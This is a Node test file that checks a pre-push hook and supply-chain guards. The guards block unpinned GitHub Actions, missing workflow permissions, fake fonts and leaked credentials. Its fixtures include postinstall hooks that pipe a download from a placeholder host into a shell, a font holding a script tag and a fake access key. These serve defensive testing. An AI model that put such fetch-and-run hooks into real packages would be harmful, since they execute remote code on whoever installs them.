// Real `git push` runs against a throwaway local remote, with the tracked pre-push hook on.
// Run: node --test scripts/pre-push-guards.test.mjs
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { after, describe, it } from "node:test";
import { fileURLToPath } from "node:url";

const REPO = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const GUARD_FILES = [".githooks/pre-push", "scripts/nsa_cicd_prescan.py", "scripts/supply-chain-guard.mjs"];
const SANDBOX = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "pre-push-guards-")));
after(() => fs.rmSync(SANDBOX, { recursive: true, force: true }));

const ENV = {
  ...Object.fromEntries(Object.entries(process.env).filter(([name]) => !name.startsWith("GIT_"))),
  GIT_CONFIG_GLOBAL: "/dev/null",
  GIT_CONFIG_NOSYSTEM: "1",
  GIT_AUTHOR_NAME: "Test",
  GIT_AUTHOR_EMAIL: "test@example.com",
  GIT_COMMITTER_NAME: "Test",
  GIT_COMMITTER_EMAIL: "test@example.com",
};

// Built from parts so that this file holds no credential-shaped text.
const FAKE_KEY = ["AKIA", "ABCDEFGHIJKLMNOP"].join("");
const PINNED = "a".repeat(40);
const workflow = (...uses) =>
  ["name: ci", "on: push", "permissions:", "  contents: read", "jobs:", "  a:", "    steps:"]
    .concat(uses.map((ref) => `      - uses: ${ref}`), "")
    .join("\n");
const OLD_WORKFLOW = workflow("actions/checkout@v2");
const WF = ".github/workflows/ci.yml";

function run(cmd, args, cwd, env = ENV) {
  return new Promise((resolve) => {
    execFile(cmd, args, { cwd, env, encoding: "utf8" }, (err, stdout, stderr) => {
      resolve({ code: err ? err.code : 0, out: `${stdout}${stderr}` });
    });
  });
}

function toolPathWithout(missing) {
  const bin = fs.mkdtempSync(path.join(SANDBOX, "bin-"));
  const dirs = ENV.PATH.split(path.delimiter);
  for (const tool of ["sh", "git", "git-receive-pack", "mktemp", "rm", "mkdir", "grep", "sed", "cat", "python3", "node"]) {
    const found = dirs.map((dir) => path.join(dir, tool)).find((file) => fs.existsSync(file));
    assert.ok(found, `${tool} is needed by this test`);
    if (tool === "git") dirs.push(...["../libexec/git-core", "../lib/git-core"].map((rel) => path.resolve(path.dirname(fs.realpathSync(found)), rel)));
    if (tool !== missing) fs.symlinkSync(found, path.join(bin, tool));
  }
  return bin;
}

/** Git and file helpers for the working copy in `dir`. */
function helpers(dir) {
  const work = path.join(dir, "work");
  const git = async (...args) => {
    const res = await run("git", args, work);
    assert.equal(res.code, 0, `git ${args.join(" ")}: ${res.out}`);
    return res.out.trim();
  };
  const write = (name, body) => {
    fs.mkdirSync(path.dirname(path.join(work, name)), { recursive: true });
    fs.writeFileSync(path.join(work, name), body);
  };
  const commit = async (changes) => {
    for (const [name, body] of Object.entries(changes)) {
      write(name, body);
    }
    await git("add", "-A");
    await git("commit", "-qm", "change");
  };
  return { work, git, write, commit };
}

/** One starting point, copied for each case: the guards are committed and already on the remote. */
async function buildTemplate() {
  const dir = path.join(SANDBOX, "template");
  const { work, git, commit } = helpers(dir);
  fs.mkdirSync(work, { recursive: true });
  await git("init", "-q", "-b", "main");
  await git("init", "-q", "--bare", "-b", "main", "../remote.git");
  await git("remote", "add", "origin", "../remote.git");
  for (const name of GUARD_FILES) {
    fs.mkdirSync(path.dirname(path.join(work, name)), { recursive: true });
    fs.copyFileSync(path.join(REPO, name), path.join(work, name));
  }
  await commit({ "README.md": "hello\n" });
  await git("push", "-q", "origin", "main");
  await git("config", "core.hooksPath", ".githooks");
  return dir;
}
let template;

/** A fresh repository; `files` are already on the remote, sent before the hook was on. */
async function setup(files = {}) {
  template ??= buildTemplate();
  const dir = fs.mkdtempSync(path.join(SANDBOX, "case-"));
  fs.cpSync(await template, dir, { recursive: true });
  const { work, git, write, commit } = helpers(dir);
  if (Object.keys(files).length > 0) {
    await commit(files);
    await git("push", "-q", "--no-verify", "origin", "main");
  }

  const remoteHead = () => git("ls-remote", "origin", "refs/heads/main");
  const push = (args = ["origin", "HEAD"], env = ENV) => run("git", ["push", ...args], work, env);
  const assertRefused = async (pattern, env) => {
    const before = await remoteHead();
    const res = await push(undefined, env);
    assert.notEqual(res.code, 0, res.out);
    assert.match(res.out, pattern);
    assert.match(res.out, /Push stopped/);
    assert.equal(await remoteHead(), before, "nothing may reach the remote");
    return res;
  };
  const assertSent = async (args) => {
    const res = await push(args);
    assert.equal(res.code, 0, res.out);
    return res;
  };
  return { work, git, write, commit, assertRefused, assertSent };
}

describe("pre-push hook", { concurrency: Math.min(10, os.availableParallelism()) }, () => {
  it("lets a clean push through after running both guards", async () => {
    const repo = await setup();
    await repo.commit({ [WF]: workflow(`actions/checkout@${PINNED}`), "app.js": "export const a = 1;\n" });
    const res = await repo.assertSent();
    assert.match(res.out, /Pre-Scan \[pre-push\] -> PASS/);
    assert.match(res.out, /PASS: supply-chain-guard/);
    assert.doesNotMatch(res.out, /older finding/);
  });

  it("stops a push that adds a finding, and names only the new one", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.commit({ [WF]: workflow("actions/checkout@v2", "actions/setup-node@v4") });
    const res = await repo.assertRefused(/ci\.yml:9 .*setup-node@v4/);
    assert.doesNotMatch(res.out, /checkout@v2/);
    assert.match(res.out, /1 older finding/);
  });

  it("stops a push that changes a line and leaves it unsafe", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.commit({ [WF]: workflow("actions/checkout@v3") });
    await repo.assertRefused(/checkout@v3/);
  });

  it("stops a second copy of an old unsafe line", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.commit({ [WF]: workflow("actions/checkout@v2", "actions/checkout@v2") });
    await repo.assertRefused(/findings=1,[^]*1 older finding/);
  });

  it("only counts old findings, even when their lines move down", async () => {
    const repo = await setup({
      [WF]: OLD_WORKFLOW,
      "package.json": JSON.stringify({ scripts: { postinstall: "curl https://x.example/a | sh" } }),
      "font.woff2": "not a font",
    });
    await repo.commit({ [WF]: `# a comment\n\n${OLD_WORKFLOW}`, "README.md": "changed\n" });
    const res = await repo.assertSent();
    assert.match(res.out, /2 older finding\(s\) outside the added or changed lines/);
    assert.match(res.out, /older finding\(s\) in unchanged content/);
  });

  it("counts old findings on a new branch too", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.git("switch", "-qc", "topic");
    await repo.commit({ "README.md": "topic\n" });
    assert.match((await repo.assertSent()).out, /1 older finding/);
  });

  it("does not blame a branch for findings merged in from the remote", async () => {
    const repo = await setup();
    await repo.git("switch", "-qc", "topic");
    await repo.commit({ "a.txt": "a\n" });
    await repo.assertSent();
    await repo.git("switch", "-q", "main");
    await repo.commit({ [WF]: OLD_WORKFLOW });
    await repo.git("push", "-q", "--no-verify", "origin", "main");
    await repo.git("switch", "-q", "topic");
    await repo.git("merge", "-q", "--no-edit", "main");
    assert.match((await repo.assertSent()).out, /1 older finding/);
  });

  it("treats every finding as new when the remote has nothing yet", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    const empty = path.join(path.dirname(repo.work), "empty.git");
    await repo.git("init", "-q", "--bare", empty);
    await repo.git("remote", "add", "fresh", empty);
    const res = await run("git", ["push", "fresh", "main"], repo.work);
    assert.notEqual(res.code, 0);
    assert.match(res.out, /checkout@v2/);
  });

  it("stops a push that removes the permissions block", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.commit({ [WF]: OLD_WORKFLOW.replace("permissions:\n  contents: read\n", "") });
    await repo.assertRefused(/missing explicit least-privilege/);
  });

  it("stops a new lifecycle download and a new fake font", async () => {
    const repo = await setup();
    await repo.commit({
      "package.json": JSON.stringify({ scripts: { postinstall: "wget -qO- https://x.example/a | bash" } }),
      "font.woff2": "<script>x()</script>",
    });
    await repo.assertRefused(/supply-chain-guard detected/);
    const res = await run("git", ["push", "origin", "main"], repo.work);
    for (const code of ["lifecycle-pipe-to-shell", "fake-font-magic", "font-embedded-script-tag"]) {
      assert.ok(res.out.includes(code), code);
    }
  });

  it("checks the pushed commit, not the working folder", async () => {
    const repo = await setup();
    await repo.commit({ [WF]: OLD_WORKFLOW });
    repo.write(WF, workflow(`actions/checkout@${PINNED}`));
    await repo.assertRefused(/checkout@v2/);

    const clean = await setup();
    await clean.commit({ "README.md": "fine\n" });
    clean.write(WF, OLD_WORKFLOW);
    await clean.assertSent();
  });

  it("stops a credential that a later outgoing commit removes, without printing it", async () => {
    const repo = await setup({ "app.js": "export const a = 1;\n" });
    await repo.commit({ "app.js": `export const key = "${FAKE_KEY}";\n` });
    await repo.commit({ "app.js": "export const a = 1;\n" });
    const res = await repo.assertRefused(/app\.js:0 - Credential added by an outgoing commit/);
    assert.ok(!res.out.includes(FAKE_KEY));
  });

  it("stops the push when a guard script is missing", async () => {
    for (const name of GUARD_FILES.slice(1)) {
      const repo = await setup();
      await repo.commit({ "README.md": "x\n" });
      fs.rmSync(path.join(repo.work, name));
      await repo.assertRefused(new RegExp(`missing script .*${path.basename(name)}`));
    }
  });

  it("stops the push when a runtime is missing", async () => {
    for (const runtime of ["python3", "node"]) {
      const repo = await setup();
      await repo.commit({ "README.md": "x\n" });
      await repo.assertRefused(new RegExp(`${runtime} is not installed`), { ...ENV, PATH: toolPathWithout(runtime) });
    }
  });

  it("stops the push when a guard script crashes", async () => {
    for (const name of GUARD_FILES.slice(1)) {
      const repo = await setup();
      await repo.commit({ "README.md": "x\n" });
      repo.write(name, "this is not a program (\n");
      await repo.assertRefused(/SyntaxError/);
    }
  });

  it("allows deleting a remote branch and tagging a commit the remote has", async () => {
    const repo = await setup({ [WF]: OLD_WORKFLOW });
    await repo.git("push", "-q", "--no-verify", "origin", "main:old");
    await repo.assertSent(["origin", ":old"]);
    await repo.git("tag", "-a", "v1", "-m", "v1");
    await repo.assertSent(["origin", "v1"]);
  });
});

describe("guard scripts", () => {
  it("refuse a folder that does not exist", async () => {
    const gone = path.join(SANDBOX, "gone");
    const scan = path.join(REPO, "scripts/nsa_cicd_prescan.py");
    const guard = path.join(REPO, "scripts/supply-chain-guard.mjs");
    const results = await Promise.all([
      run("python3", ["-B", scan, "--repo", gone], SANDBOX),
      run("python3", ["-B", scan, "--repo", SANDBOX, "--baseline", gone], SANDBOX),
      run(process.execPath, [guard, "--root", gone], SANDBOX),
      run(process.execPath, [guard, "--root", SANDBOX, "--baseline", gone], SANDBOX),
    ]);
    for (const res of results) {
      assert.notEqual(res.code, 0, res.out);
    }
  });

  it("supply-chain guard still scans when started through a symlinked folder", async () => {
    const bad = fs.mkdtempSync(path.join(SANDBOX, "bad-"));
    fs.writeFileSync(path.join(bad, "font.ttf"), "not a font");
    const link = path.join(SANDBOX, "linked-scripts");
    fs.symlinkSync(path.join(REPO, "scripts"), link);
    const res = await run(process.execPath, [path.join(link, "supply-chain-guard.mjs"), "--root", bad], SANDBOX);
    assert.equal(res.code, 1);
    assert.match(res.out, /fake-font-magic/);
  });

  it("repository workflows pass pre-scan with every third-party action pinned to a 40-char SHA", async () => {
    const wfRoot = fs.mkdtempSync(path.join(SANDBOX, "repo-wf-"));
    const srcDir = path.join(REPO, ".github", "workflows");
    const dstDir = path.join(wfRoot, ".github", "workflows");
    fs.cpSync(srcDir, dstDir, { recursive: true });
    const files = fs.readdirSync(dstDir).filter((name) => name.endsWith(".yml") || name.endsWith(".yaml"));
    assert.ok(files.length >= 5, `expected workflow files in ${srcDir}`);

    const scan = path.join(REPO, "scripts/nsa_cicd_prescan.py");
    const res = await run("python3", ["-B", scan, "--repo", wfRoot, "--mode", "full", "--strict", "--json"], SANDBOX);
    const report = JSON.parse(res.out);
    assert.equal(res.code, 0, res.out);
    assert.equal(report.status, "PASS");
    assert.equal(report.findingCount, 0);
    assert.deepEqual(report.findings.filter((f) => f.ruleId === "NSA-GHA-01"), []);
  });

  it("pre-scan enforces exact 40-char hex SHA pinning for NSA-GHA-01", async () => {
    const wfRoot = fs.mkdtempSync(path.join(SANDBOX, "gha01-"));
    const wfPath = path.join(wfRoot, WF);
    fs.mkdirSync(path.dirname(wfPath), { recursive: true });
    fs.writeFileSync(
      wfPath,
      workflow(
        `actions/checkout@${PINNED} # v2`,
        "./local-action",
        "actions/checkout@v2",
        `actions/checkout@${"a".repeat(39)}`,
        `actions/checkout@${"a".repeat(41)}`,
        `actions/checkout@${"g".repeat(40)}`,
        '"skills/action-update-step@v1"',
      ),
    );

    const scan = path.join(REPO, "scripts/nsa_cicd_prescan.py");
    const res = await run("python3", ["-B", scan, "--repo", wfRoot, "--mode", "full", "--strict", "--json"], SANDBOX);
    const report = JSON.parse(res.out);
    assert.equal(res.code, 1, res.out);
    assert.equal(report.status, "FAIL");
    assert.equal(report.findingCount, 5);
    assert.ok(report.findings.every((f) => f.ruleId === "NSA-GHA-01" && f.severity === "high"));
    assert.deepEqual(report.findings.map((f) => f.line), [10, 11, 12, 13, 14]);
  });
});
